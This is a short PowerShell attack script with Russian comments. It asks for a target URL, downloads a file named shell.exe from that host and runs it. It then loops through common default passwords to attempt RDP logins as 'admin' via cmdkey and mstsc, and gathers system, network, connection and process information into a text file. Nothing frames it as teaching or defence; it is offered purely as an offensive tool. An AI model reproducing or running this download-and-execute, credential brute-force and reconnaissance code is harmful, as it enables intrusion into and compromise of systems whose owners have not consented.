$target = Read-Host "URL"

# Скачивание и выполнение
Invoke-WebRequest -Uri "$target/shell.exe" -OutFile "shell.exe"
Start-Process "shell.exe"

# Брутфорс RDP
$passwords = @("admin", "root", "password", "123456")
foreach($pass in $passwords) {
    cmdkey /generic:$target /user:"admin" /pass:$pass
    mstsc /restrictedadmin
}

# Сбор информации
systeminfo > info.txt
ipconfig /all >> info.txt
netstat -an >> info.txt
tasklist >> info.txt